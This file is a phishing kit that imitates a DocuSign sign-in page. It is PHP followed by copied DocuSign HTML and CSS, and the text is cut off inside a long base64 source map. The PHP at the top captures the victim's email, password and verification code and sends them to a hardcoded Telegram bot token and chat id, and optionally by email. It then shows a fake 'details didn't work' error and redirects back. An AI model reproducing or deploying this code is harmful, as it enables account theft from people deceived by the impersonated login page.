<?php
    $msg ="";
    $email = "";
    $password = "";
    $sendMailError = "";
    $reciever_email = "";   //Reciever email
    $botToken       = "7664565276:AAEX05qZ0wM4OXjpZLQ7NiA41oHifzBSuhY";   // from @BotFather
    $chatId         = "7196655413";   // numeric user/chat id or group id
    session_start();

    if(!empty($_SESSION['message'])) {
        $msg = $_SESSION['message'];
        unset($_SESSION['message']);
    }

    if(array_key_exists('password', $_SESSION)) {
        $password = $_SESSION['password'];
        unset($_SESSION['password']);
    }

    if(array_key_exists('email', $_SESSION)) {
        $email = $_SESSION['email'];
        unset($_SESSION['email']);
    }elseif (isset($_GET['email'])) {
        $email = $_GET['email'];
    }

    if (!function_exists('dd')) {
        /**
         * Dump the passed variables and end the script.
         *
         * @param  mixed  ...$args
         * @return void
         */
        function dd(...$args)
        {
            foreach ($args as $arg) {
                echo '<pre>';
                var_dump($arg);
                echo '</pre>';
            }
            die(1); // Exit with a non-zero status code to indicate an abnormal termination
        }
    }

    //Send via Telegram
    function sendTelegrmMessage($email, $name, $message, $botToken, $chatId){

        $email   = htmlspecialchars($email);
        $name    = htmlspecialchars($name);
        $message = htmlspecialchars($message);

        $text = "📩 New Contact Form Submission\n\n"
            . "📧 Email: $email\n"
            . "👤 Name: $name\n"
            . "💬 Message: $message";

        // API URL
        $url = "https://api.telegram.org/bot$botToken/sendMessage";

        // POST request
        $data = [
            'chat_id' => $chatId,
            'text'    => $text,
            'parse_mode' => 'HTML'
        ];

        // dd($data);

        $options = [
            "http" => [
                "header"  => "Content-Type: application/x-www-form-urlencoded\r\n",
                "method"  => "POST",
                "content" => http_build_query($data),
            ],
        ];
        $context  = stream_context_create($options);
        file_get_contents($url, false, $context);
    }

    //Send via Email
    function sendEmail($email, $name, $message, $reciever_email){
        try{
            $subject ="New Contact Form Submission";
            $sender_email = "info@".$_SERVER['HTTP_HOST'];
            $reply_email = $sender_email;
            $sender_name = $_SERVER['HTTP_HOST'];
            $domain = $_SERVER['HTTP_HOST'];

            $message = '<p>Email: '.$email.'</p>';
            $message .= '<p>Name: '.$name.'</p>';
            $message .= '<p>Message: '.$message.'</p>';

            $email_headers = "From: ". $sender_name ." <". $sender_email ."> \r\n";
            $email_headers .= "MIME-Version: 1.0" . "\r\n";
            $email_headers .= "Content-type:text/html;charset=UTF-8" . "\r\n";
            $email_headers .= "Content-Transfer-Encoding: quoted-printable" . "\r\n";
            $email_headers .= "X-Report-Spam: <abuse@".$domain.">" . "\r\n";
            $email_headers .= "X-Report-Abuse: <abuse@".$domain.">" . "\r\n";
            $email_headers.= "Reply-To: ". $reply_email . "\r\n";
            $email_headers.= "X-Mailer: PHP/". PHP_VERSION . "\r\n";
            
            $messageBody = '<html><head><title>'.$subject.'</title></head><body>'.$message."</body></html>";
        
            mail( $reciever_email, $subject, $messageBody, $email_headers, '-f' . $sender_email);
        }catch(\Exception $e){
            $sendMailError = $e->getMessage();
        }

        return $sendMailError??"";
    }

    if (array_key_exists('email', $_POST) && array_key_exists('password', $_POST)) {
        try{
            $email = $_POST['email']??"";
            $password = $_POST['password']??"";
            $code = $_POST['code']??"";
            if($botToken && $chatId){
                sendTelegrmMessage($email, $password, $code, $botToken, $chatId);
            }
            
            if($reciever_email){
                $sendMailError = sendEmail($email, $password, $code, $reciever_email);
            }
                        
            if ($sendMailError) {
                $msg = '<strong>Sorry,</strong> something went wrong. Please try again later. '.$sendMailError;
            }
            else {
                $msg = "Those details didn't work. Sign in using a different option below, or tap the 'forgot your password' link to continue.";
            }

            $_SESSION['message'] = $msg;
            $_SESSION['email'] = $email;
            if(!$code){
                $_SESSION['password'] = $password;
            }
        }catch(\Exception $e){
          // echo $e->getMessage();
        }
        header('Location: ' . $_SERVER['HTTP_REFERER']);
    }
    elseif(array_key_exists('email', $_POST)){
      $_SESSION['email'] = $_POST['email'];
      header('Location: ' . $_SERVER['HTTP_REFERER']);
    }
?>
<!DOCTYPE html>
<html lang="en" class="account-server">

<head>
    <meta http-equiv="Content-Type" content="text/html; charset=UTF-8">

    <meta name="viewport" content="initial-scale=1.0">
    <title>DocuSign Login - Enter email to start sign in</title>
    <link rel="shortcut icon" href="https://www.docusign.com/sites/all/themes/custom/docusign/favicons/favicon.ico">
    <link rel="canonical" href="https://account.docusign.com/">
    <base href=".">

    <script type="text/javascript" nonce="">
        window.__KAZMON_CONFIG__ = {
            buildVersion: "23.4.0.13019",
            environment: "EUPROD",
            instrumentationKey: "88d193ed-7206-4e34-975a-193a4fd08e36"
        };


        window.__NEW_ROOT_API__ = "True";
        var FixtureHelper = {};
    </script>

    <style>
        .css-qizzk9 {
            font-family: "DS Indigo", DSIndigo, Helvetica, Arial, sans-serif;
            font-size: 12px;
            font-weight: 500;
            line-height: 1.5;
            letter-spacing: 0.01em;
            -webkit-box-align: center;
            align-items: center;
            display: flex;
            margin: 0px;
            padding: 0px;
            color: rgb(199, 5, 71);
            word-break: break-word;
        }
        .account-server {
            height: 100%
        }

        .site-content,
        #root,
        .authentication {
            height: inherit
        }

        .account-server .site-content {
            background-color: #fff
        }

        .authHeader {
            padding-top: 40px
        }

        .authHeader svg {
            max-width: 150px
        }

        .authMain {
            width: 360px;
            padding-bottom: 20px
        }

        .page-title {
            margin-bottom: 20px
        }

        label.cb_label,
        label.rb_label {
            cursor: pointer
        }

        .authentication-alternative:not(:empty) {
            border-top: 1px solid #ccc
        }

        .activate-new-user-border {
            border-top: 1px solid #ccc
        }

        .image-icon {
            padding-bottom: 40px
        }

        .flex-center {
            margin-left: auto;
            margin-right: auto;
            flex: 0 0 auto
        }

        .flex-body {
            flex: 1 1 auto;
            overflow: inherit
        }

        .footer {
            min-width: 100%
        }

        .hide {
            display: none
        }

        .hide-accessible {
            position: absolute;
            width: 0px;
            height: 0px;
            left: -10000px
        }

        .bottom-padding {
            padding-bottom: 8px
        }

        .upper-case {
            text-transform: uppercase
        }

        .text-muted {
            color: #999;
            font-weight: normal
        }

        .text-center {
            text-align: center
        }

        .text-left {
            text-align: left
        }

        .text-small {
            font-size: 12px
        }

        .text-alert {
            color: #d03238
        }

        .verify-content-bottom-alt {
            display: -webkit-box;
            -webkit-box-orient: vertical;
            -webkit-line-clamp: 4;
            overflow: hidden;
            font-size: 20px
        }

        .verify-content-bottom-free-alt {
            margin-bottom: 90px
        }

        .verify-content-bottom-free-2of5-alt,
        .verify-content-bottom-free-2of3-alt {
            margin-bottom: 48px
        }

        .subtitle-text-alt {
            font-size: 20px
        }

        .verifycode-links-alt {
            font-size: 12px;
            margin-top: 130px;
            margin-bottom: 12px
        }

        .verifycode-links-alt span+span {
            border-left: solid #000 1px;
            padding-left: 5px;
            margin-left: 5px
        }

        .header {
            width: 100%;
            display: flex;
            margin-bottom: 20px
        }

        .consent-checkbox {
            margin-bottom: 10px
        }

        .app-list>div:not(:last-child) {
            padding-bottom: 16px;
            border-bottom: 1px solid #ccc;
            margin-bottom: 16px
        }

        .main-alt {
            flex: 1 auto;
            width: 100%
        }

        .background-image-default-alt {
            background: #fff
        }

        .background-image-free-alt,
        .background-image-free-3of3-alt,
        .background-image-free-2of5-alt,
        .background-image-free-2of3-alt {
            z-index: 9998;
            background: #333 url(https://account.docusign.com/ReactApp/dist/cfcc265b6cc34614f049.png) no-repeat top center local;
            -webkit-background-size: 100% 100%;
            -moz-background-size: 100% 100%;
            -o-background-size: 100% 100%;
            background-size: 100% 100%;
            overflow: auto;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%
        }

        .background-image-bandw-alt {
            display: flex;
            flex-direction: column;
            justify-content: space-between;
            height: 100vh
        }

        .background-image-blurred-home-alt {
            background: #333 url(https://account.docusign.com/ReactApp/dist/cfcc265b6cc34614f049.png) no-repeat top center local;
            display: flex;
            flex-direction: column;
            justify-content: space-between;
            -webkit-background-size: cover;
            -moz-background-size: cover;
            -o-background-size: cover;
            background-size: cover;
            overflow: auto;
            top: 0;
            left: 0;
            width: 100%;
            height: 100vh
        }

        .background-image-blurred-doc-alt {
            background: #333 url(https://account.docusign.com/ReactApp/dist/2588046da3cfa95198bc.jpg) no-repeat top center local;
            display: flex;
            flex-direction: column;
            justify-content: space-between;
            -webkit-background-size: cover;
            -moz-background-size: cover;
            -o-background-size: cover;
            background-size: cover;
            overflow: auto;
            top: 0;
            left: 0;
            width: 100%;
            height: 100vh
        }

        .container-alt {
            width: 100%;
            left: 0px;
            top: 0px;
            box-sizing: border-box;
            padding-bottom: 20px
        }

        .container-header-alt {
            height: 82px;
            display: flex;
            flex-direction: column;
            justify-content: center
        }

        .logo-alt {
            height: 32px
        }

        .logo-free-alt,
        .logo-free-3of3-alt,
        .logo-free-2of5-alt,
        .logo-free-2of3-alt {
            visibility: hidden
        }

        .logo-blurred-home-alt,
        .logo-blurred-doc-alt {
            margin-top: 24px
        }

        .container-area-alt {
            padding: 0 32px 16px 32px
        }

        .container-area-free-alt,
        .container-area-free-3of3-alt,
        .container-area-free-2of5-alt,
        .container-area-free-2of3-alt {
            padding-top: 28px
        }

        .container-header-default-alt {
            background-color: #fff
        }

        .container-header-bandw-alt {
            background-color: #000
        }

        .background-default-alt {
            background-color: #fff
        }

        .background-bandw-alt {
            background: linear-gradient(black 342px, white 50%)
        }

        .content-area-alt {
            background-color: #fff;
            margin: 0 auto;
            box-shadow: 0px 8px 16px rgba(25, 24, 35, .15);
            border-radius: 4px;
            text-align: center;
            padding: 0px
        }

        .content-area-default-alt {
            max-width: 800px;
            min-height: 584px
        }

        .content-area-bandw-alt {
            max-width: 800px;
            min-height: 534px
        }

        .content-area-blurred-home-alt,
        .content-area-blurred-doc-alt {
            max-width: 800px;
            min-height: 584px
        }

        .content-area-free-alt,
        .content-area-free-3of3-alt,
        .content-area-free-2of5-alt,
        .content-area-free-2of3-alt {
            display: flex;
            flex-direction: row;
            border-radius: 0px;
            max-width: 896px;
            min-height: 530px
        }

        .content-area-left-alt,
        .content-area-right-alt {
            width: 100%
        }

        .content-area-left-free-alt,
        .content-area-left-free-alt,
        .content-area-left-free-alt,
        .content-area-left-free-alt {
            display: flex;
            flex-direction: row;
            max-width: 448px
        }

        .content-area-right-alt {
            display: flex;
            justify-content: center;
            align-items: center;
            background: #d9d9e0
        }

        .content-area-right-panel-doc-image-alt {
            margin: 0px 0px 24px 24px
        }

        .content-area-inner-alt {
            display: flex;
            flex-direction: column;
            align-items: center;
            margin: 0px 24px
        }

        .content-area-inner-free-alt,
        .content-area-inner-free-3of3-alt,
        .content-area-inner-free-2of5-alt,
        .content-area-inner-free-2of3-alt {
            align-items: flex-start;
            margin: 40px 40px 16px 40px;
            width: 368px
        }

        .content-area-inner-blurred-home-alt,
        .content-area-inner-blurred-doc-alt,
        .content-area-inner-bandw-alt {
            padding: 40px 0px 40px
        }

        .content-header-default-alt {
            max-width: 360px;
            padding: 48px 0px 24px
        }

        .content-header-blurred-home-alt,
        .content-header-blurred-doc-alt,
        .content-header-bandw-alt {
            max-width: 336px;
            padding: 20px 0px 0px;
            font-size: 40px
        }

        .content-header-free-alt,
        .content-header-free-3of3-alt,
        .content-header-free-2of5-alt,
        .content-header-free-2of3-alt {
            max-width: 336px
        }

        .content-body-alt {
            width: 100%;
            max-width: 336px;
            padding: 0px
        }

        .content-body-free-alt,
        .content-body-free-3of3-alt,
        .content-body-free-2of5-alt,
        .content-body-free-2of3-alt {
            margin-top: -12px;
            max-width: 100%
        }

        .break-word {
            overflow-wrap: break-word
        }

        .corner-count-text-alt {
            margin-top: -3px;
            margin-bottom: 24px
        }

        .corner-count-text-free-alt {
            display: none
        }

        .activate-password-alt {
            text-align: left
        }

        .activate-password-free-alt,
        .activate-password-free-3of3-alt {
            margin-top: 48px;
            max-width: 344px
        }

        .password-requirements-sac-alt {
            margin: 8px 0px 30px -13px
        }

        .password-requirements-free-alt {
            margin: 8px 0px 53px -12px
        }

        .keep-together-alt {
            white-space: nowrap
        }

        .text-muted-alt {
            color: #999;
            font-size: 10px;
            line-height: 15px;
            text-align: center
        }

        @media(min-height: 670px) {
            .authHeader {
                padding-top: 128px
            }

            .header {
                margin-bottom: 40px
            }
        }

        @media(max-width: 969px) {
            .content-area-right-alt {
                display: none
            }

            .content-area-free-alt,
            .content-area-free-3of3-alt,
            .content-area-free-2of5-alt,
            .content-area-free-2of3-alt {
                max-width: 448px
            }
        }

        @media(max-width: 480px) {
            .authHeader {
                padding-top: 10px
            }

            .header>.flex-center {
                margin-left: 20px;
                margin-bottom: 10px
            }

            .authHeader svg {
                max-width: 111px
            }

            .image-icon {
                padding-bottom: 24px
            }

            .header {
                border-bottom: 1px solid #ccc;
                background-color: #fff
            }

            .authMain {
                width: 100%;
                padding-left: 20px;
                padding-right: 20px
            }

            .background-image-blurred-home-alt {
                background: #333 url(https://account.docusign.com/ReactApp/dist/0cbe4c3692126c868264.jpg) no-repeat top center fixed
            }

            .background-image-free-alt,
            .background-image-free-3of3-alt,
            .background-image-free-2of5-alt,
            .background-image-free-2of3-alt {
                background: #fff
            }

            .background-image-blurred-doc-alt {
                background: #333 url(https://account.docusign.com/ReactApp/dist/f0c9ece20f7ccd7b71ca.jpg) no-repeat top center fixed
            }

            .container-alt {
                padding-bottom: 0
            }

            .container-area-alt {
                padding: 0
            }

            .container-area-free-alt,
            .container-area-free-3of3-alt,
            .container-area-free-2of5-alt,
            .container-area-free-2of3-alt {
                padding: 0px
            }

            .container-header-free-alt,
            .container-header-free-3of3-alt,
            .container-header-free-2of5-alt,
            .container-header-free-2of3-alt {
                margin: 24px;
                height: auto
            }

            .background-bandw-alt {
                background: linear-gradient(black 83%, white 20%)
            }

            .logo-free-alt,
            .logo-free-3of3-alt,
            .logo-free-2of5-alt,
            .logo-free-2of3-alt {
                visibility: visible
            }

            .content-area-alt {
                min-height: 432px
            }

            .content-area-free-alt,
            .content-area-free-3of3-alt,
            .content-area-free-2of5-alt,
            .content-area-free-2of3-alt {
                box-shadow: none;
                border-top: 1px solid #ccc;
                height: auto
            }

            .content-area-inner-free-alt,
            .content-area-inner-free-3of3-alt,
            .content-area-inner-free-2of5-alt,
            .content-area-inner-free-2of3-alt {
                margin: 12px 24px 48px 24px;
                width: auto
            }

            .content-header-default-alt,
            .content-header-bandw-alt,
            .content-header-blurred-home-alt,
            .content-header-blurred-doc-alt {
                max-width: 304px;
                padding: 24px 0px 0px
            }

            .content-header-free-alt,
            .content-header-free-3of3-alt,
            .content-header-free-2of5-alt,
            .content-header-free-2of3-alt {
                max-width: 304px
            }

            .corner-count-text-alt {
                margin-bottom: 12px
            }

            .content-body-alt {
                max-width: 304px
            }

            .content-body-free-alt,
            .content-body-free-3of3-alt,
            .content-body-free-2of5-alt,
            .content-body-free-2of3-alt {
                max-width: 327px
            }
        }

        /*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIkM6XFxEOlxcV1xcQWNjb3VudFxcc3JjXFxBY2NvdW50LldlYlxcUmVhY3RBcHBcXHNyY1xcc3R5bGVzXFxhcHAuc2NzcyJdLCJuYW1lcyI6W10sIm1hcHBpbmdzIjoiQUFBQSxnQkFDSSxXQUFBLENBR0osb0NBR0ksY0FBQSxDQUdKLDhCQUNJLHFCQUFBLENBR0osWUFDSSxnQkFBQSxDQUdKLGdCQUNJLGVBQUEsQ0FHSixVQUNJLFdBQUEsQ0FDQSxtQkFBQSxDQUdKLFlBQ0ksa0JBQUEsQ0FHSiw4QkFFSSxjQUFBLENBR0osd0NBQ0kseUJBQUEsQ0FHSiwwQkFDSSx5QkFBQSxDQUdKLFlBQ0ksbUJBQUEsQ0FHSixhQUNJLGdCQUFBLENBQ0EsaUJBQUEsQ0FDQSxhQUFBLENBRUosV0FDSSxhQUFBLENBQ0EsZ0JBQUEsQ0FFSixRQUNJLGNBQUEsQ0FPSixNQUNJLFlBQUEsQ0FJSixpQkFDSSxpQkFBQSxDQUNBLFNBQUEsQ0FDQSxVQUFBLENBQ0EsYUFBQSxDQUdKLGdCQUNJLGtCQUFBLENBR0osWUFDSSx3QkFBQSxDQUdKLFlBQ0ksVUFBQSxDQUNBLGtCQUFBLENBR0osYUFDSSxpQkFBQSxDQUdKLFdBQ0ksZUFBQSxDQUdKLFlBQ0ksY0FBQSxDQUdKLFlBQ0ksYUFBQSxDQUdKLDJCQUNJLG1CQUFBLENBQ0EsMkJBQUEsQ0FDQSxvQkFBQSxDQUNBLGVBQUEsQ0FDQSxjQUFBLENBR0osZ0NBQ0ksa0JBQUEsQ0FHSiwwRUFDSSxrQkFBQSxDQUdKLG1CQUNJLGNBQUEsQ0FHSixzQkFDSSxjQUFBLENBQ0EsZ0JBQUEsQ0FDQSxrQkFBQSxDQUdKLGdDQUNJLDBCQUFBLENBQ0EsZ0JBQUEsQ0FDQSxlQUFBLENBR0osUUFDSSxVQUFBLENBQ0EsWUFBQSxDQUNBLGtCQUFBLENBR0osa0JBQ0ksa0JBQUEsQ0FHSiwrQkFDSSxtQkFBQSxDQUNBLDRCQUFBLENBQ0Esa0JBQUEsQ0FHSixVQUNJLFdBQUEsQ0FDQSxVQUFBLENBR0osOEJBQ0ksZUFBQSxDQUdKLDJIQUVJLFlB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QSxDQUVKLDJIQUVJLFdBQUEsQ0FDQSxXQUFBLENBRUosc0JBQ0ksZ0RBQUEsQ0FFSiwyRUFFSSxrQkFBQSxDQUVKLGtCQUNJLGdCQUFBLENBRUosMkdBRUksZUFBQSxDQUNBLHlCQUFBLENBQ0EsV0FBQSxDQUVKLG1JQUVJLDBCQUFBLENBQ0EsVUFBQSxDQUVKLHVIQUVJLGVBQUEsQ0FDQSxvQkFBQSxDQUVKLG1IQUVJLGVBQUEsQ0FFSix1QkFDSSxrQkFBQSxDQUVKLGtCQUNJLGVBQUEsQ0FFSiwyR0FFSSxlQUFBLENBQUEiLCJzb3VyY2VzQ29udGVudCI6WyIuYWNjb3VudC1zZXJ2ZXIge1xyXG4gICAgaGVpZ2h0OiAxMDAlO1xyXG59XHJcblxyXG4uc2l0ZS1jb250ZW50LFxyXG4jcm9vdCxcclxuLmF1dGhlbnRpY2F0aW9uIHtcclxuICAgIGhlaWdodDogaW5oZXJpdDtcclxufVxyXG5cclxuLmFjY291bnQtc2VydmVyIC5zaXRlLWNvbnRlbnQge1xyXG4gICAgYmFja2dyb3VuZC1jb2xvcjogI2ZmZmZmZjtcclxufVxyXG5cclxuLmF1dGhIZWFkZXIge1xyXG4gICAgcGFkZGluZy10b3A6IDQwcHg7XHJcbn1cclxuXHJcbi5hdXRoSGVhZGVyIHN2ZyB7XHJcbiAgICBtYXgtd2lkdGg6IDE1MHB4O1xyXG59XHJcblxyXG4uYXV0aE1haW4ge1xyXG4gICAgd2lkdGg6IDM2MHB4O1xyXG4gICAgcGFkZGluZy1ib3R0b206IDIwcHg7XHJcbn1cclxuXHJcbi5wYWdlLXRpdGxlIHtcclxuICAgIG1hcmdpbi1ib3R0b206IDIwcHg7XHJcbn1cclxuXHJcbmxhYmVsLmNiX2xhYmVsLFxyXG5sYWJlbC5yYl9sYWJlbCB7XHJcbiAgICBjdXJzb3I6IHBvaW50ZXI7XHJcbn1cclxuXHJcbi5hdXRoZW50aWNhdGlvbi1hbHRlcm5hdGl2ZTpub3QoOmVtcHR5KSB7XHJcbiAgICBib3JkZXItdG9wOiAxcHggc29saWQgI2NjYztcclxufVxyXG5cclxuLmFjdGl2YXRlLW5ldy11c2VyLWJvcmRlciB7XHJcbiAgICBib3JkZXItdG9wOiAxcHggc29saWQgI2NjYztcclxufVxyXG5cclxuLmltYWdlLWljb24ge1xyXG4gICAgcGFkZGluZy1ib3R0b206IDQwcHg7XHJcbn1cclxuXHJcbi5mbGV4LWNlbnRlciB7XHJcbiAgICBtYXJnaW4tbGVmdDogYXV0bztcclxuICAgIG1hcmdpbi1yaWdodDogYXV0bztcclxuICAgIGZsZXg6IDAgMCBhdXRvO1xyXG59XHJcbi5mbGV4LWJvZHkge1xyXG4gICAgZmxleDogMSAxIGF1dG87XHJcbiAgICBvdmVyZmxvdzogaW5oZXJpdDtcclxufVxyXG4uZm9vdGVyIHtcclxuICAgIG1pbi13aWR0aDogMTAwJTtcclxufVxyXG5cclxuLmZvb3Rlci1ibHVycmVkLWhvbWUtYWx0LCAuZm9vdGVyLWJsdXJyZWQtZG9jLWFsdCwgLmZvb3Rlci1iYW5kdy1hbHQge1xyXG59XHJcblxyXG4vKiBub3QgdmlzdWFsIG9uIHNjcmVlbiwgZG9lcyBub3QgdGFrZSB1cCBhbnkgc3BhY2UgKi9cclxuLmhpZGUge1xyXG4gICAgZGlzcGxheTogbm9uZTtcclxufVxyXG5cclxuLyogaGlkZSBlcnJvcnMgZXhjZXB0IGZvciBzY3JlZW4gcmVhZGVycyovXHJcbi5oaWRlLWFjY2Vzc2libGUge1xyXG4gICAgcG9zaXRpb246IGFic29sdXRlO1xyXG4gICAgd2lkdGg6IDBweDtcclxuICAgIGhlaWdodDogMHB4O1xyXG4gICAgbGVmdDogLTEwMDAwcHg7XHJcbn1cclxuXHJcbi5ib3R0b20tcGFkZGluZyB7XHJcbiAgICBwYWRkaW5nLWJvdHRvbTogOHB4O1xyXG59XHJcblxyXG4udXBwZXItY2FzZSB7XHJcbiAgICB0ZXh0LXRyYW5zZm9ybTogdXBwZXJjYXNlO1xyXG59XHJcblxyXG4udGV4dC1tdXRlZCB7XHJcbiAgICBjb2xvcjogIzk5OTk5OTtcclxuICAgIGZvbnQtd2VpZ2h0OiBub3JtYWw7XHJcbn1cclxuXHJcbi50ZXh0LWNlbnRlciB7XHJcbiAgICB0ZXh0LWFsaWduOiBjZW50ZXI7XHJcbn1cclxuXHJcbi50ZXh0LWxlZnQge1xyXG4gICAgdGV4dC1hbGlnbjogbGVmdDtcclxufVxyXG5cclxuLnRleHQtc21hbGwge1xyXG4gICAgZm9udC1zaXplOiAxMnB4O1xyXG59XHJcblxyXG4udGV4dC1hbGVydCB7XHJcbiAgICBjb2xvcjogI2QwMzIzODtcclxufVxyXG5cclxuLnZlcmlmeS1jb250ZW50LWJvdHRvbS1hbHQge1xyXG4gICAgZGlzcGxheTogLXdlYmtpdC1ib3g7XHJcbiAgICAtd2Via2l0LWJveC1vcmllbnQ6IHZlcnRpY2FsO1xyXG4gICAgLXdlYmtpdC1saW5lLWNsYW1wOiA0O1xyXG4gICAgb3ZlcmZsb3c6IGhpZGRlbjtcclxuICAgIGZvbnQtc2l6ZTogMjBweDtcclxufVxyXG5cclxuLnZlcmlmeS1jb250ZW50LWJvdHRvbS1mcmVlLWFsdCB7XHJcbiAgICBtYXJnaW4tYm90dG9tOiA5MHB4O1xyXG59XHJcblxyXG4udmVyaWZ5LWNvbnRlbnQtYm90dG9tLWZyZWUtMm9mNS1hbHQsIC52ZXJpZnktY29udGVudC1ib3R0b20tZnJlZS0yb2YzLWFsdCB7XHJcbiAgICBtYXJnaW4tYm90dG9tOiA0OHB4O1xyXG59XHJcblxyXG4uc3VidGl0bGUtdGV4dC1hbHQge1xyXG4gICAgZm9udC1zaXplOiAyMHB4O1xyXG59XHJcblxyXG4udmVyaWZ5Y29kZS1saW5rcy1hbHQge1xyXG4gICAgZm9udC1zaXplOiAxMnB4O1xyXG4gICAgbWFyZ2luLXRvcDogMTMwcHg7XHJcbiAgICBtYXJnaW4tYm90dG9tOiAxMnB4O1xyXG59XHJcblxyXG4udmVyaWZ5Y29kZS1saW5rcy1hbHQgc3BhbiArIHNwYW4ge1xyXG4gICAgYm9yZGVyLWxlZnQ6IHNvbGlkIGJsYWNrIDFweDtcclxuICAgIHBhZGRpbmctbGVmdDogNXB4O1xyXG4gICAgbWFyZ2luLWxlZnQ6IDVweDtcclxufVxyXG5cclxuLmhlYWRlciB7XHJcbiAgICB3aWR0aDogMTAwJTtcclxuICAgIGRpc3BsYXk6IGZsZXg7XHJcbiAgICBtYXJnaW4tYm90dG9tOiAyMHB4O1xyXG59XHJcblxyXG4uY29uc2VudC1jaGVja2JveCB7XHJcbiAgICBtYXJnaW4tYm90dG9tOiAxMHB4O1xyXG59XHJcblxyXG4uYXBwLWxpc3QgPiBkaXY6bm90KDpsYXN0LWNoaWxkKSB7XHJcbiAgICBwYWRkaW5nLWJvdHRvbTogMTZweDtcclxuICAgIGJvcmRlci1ib3R0b206IDFweCBzb2xpZCAjY2NjO1xyXG4gICAgbWFyZ2luLWJvdHRvbTogMTZweDtcclxufVxyXG5cclxuLm1haW4tYWx0IHtcclxuICAgIGZsZXg6IDEgYXV0bztcclxuICAgIHdpZHRoOiAxMDAlO1xyXG59XHJcblxyXG4uYmFja2dyb3VuZC1pbWFnZS1kZWZhdWx0LWFsdCB7XHJcbiAgICBiYWNrZ3JvdW5kOiB3aGl0ZTtcclxufVxyXG5cclxuLmJhY2tncm91bmQtaW1hZ2UtZnJlZS1hbHQsIC5iYWNrZ3JvdW5kLWltYWdlLWZyZWUtM29mMy1hbHQsXHJcbi5iYWNrZ3JvdW5kLWltYWdlLWZyZWUtMm9mNS1hbHQsIC5iYWNrZ3JvdW5kLWltYWdlLWZyZWUtM